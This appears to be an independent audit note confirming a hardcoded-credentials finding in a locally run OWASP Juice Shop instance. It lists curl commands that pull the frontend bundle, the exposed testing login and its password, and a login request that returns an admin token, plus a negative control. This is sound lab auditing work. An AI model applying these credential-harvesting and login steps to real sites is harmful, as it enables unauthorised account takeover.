# H8 Audit — exposedCredentialsChallenge

**Hypothesis:** Hardcoded testing credentials (`testing@juice-sh.op` / `IamUsedForTesting`) are exposed in client-side code and remain valid.

**Auditor method:** Independent reproduction (no verifier evidence consulted).

**Audit status:** audited-confirmed

---

## 1. Client-side exposure (live bundle)

Fetched the production frontend bundle from the running gym:

```bash
curl -s http://localhost:3000/main.js -o /tmp/juice-main.js
# size: 783793 bytes
```

Plaintext credentials appear once in the minified Angular login component:

```
testingUsername="testing@juice-sh.op";testingPassword="IamUsedForTesting"
```

Counts in `main.js`:
- `testing@juice-sh.op`: 1
- `IamUsedForTesting`: 1

Not present in `polyfills.js` or `scripts.js` (credentials ship in the main app bundle only).

Source-side corroboration (read-only clone, not used as sole proof):

`targets/juice-shop/frontend/src/app/login/login.component.ts`:

```typescript
public testingUsername = 'testing@juice-sh.op'
public testingPassword = 'IamUsedForTesting'
```

These fields are compiled into the public client bundle without stripping.

---

## 2. Credentials remain valid (login)

Independent login attempt against the live API:

```bash
curl -s -i -X POST "http://localhost:3000/rest/user/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"testing@juice-sh.op","password":"IamUsedForTesting"}'
```

**Result:** HTTP `200 OK`

Response body (token truncated in notes; structure preserved):

```json
{
  "authentication": {
    "token": "<JWT present, length 721>",
    "bid": 6,
    "umail": "testing@juice-sh.op"
  }
}
```

Decoded JWT payload claims:
- `email`: `testing@juice-sh.op`
- `role`: `admin`
- `id`: 22

### Negative control

Same email, wrong password:

```bash
curl -s -w "HTTP %{http_code}\n" -X POST "http://localhost:3000/rest/user/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"testing@juice-sh.op","password":"WrongPasswordForAudit"}'
```

**Result:** HTTP `401` — `Invalid email or password.`

Confirms success is specific to the leaked password, not an open login endpoint.

---

## 3. Verdict

| Check | Result |
|-------|--------|
| Credentials discoverable in client bundle | Yes — `main.js` |
| Login accepts those credentials | Yes — 200 + JWT |
| Account is privileged | Yes — `role: admin` |
| Wrong password rejected | Yes — 401 |

**Conclusion:** The finding is real. Hardcoded testing credentials are exposed in the publicly served frontend bundle and authenticate as a valid admin user.

**Independently reproduced:** 2026-08-02 against `http://localhost:3000`.
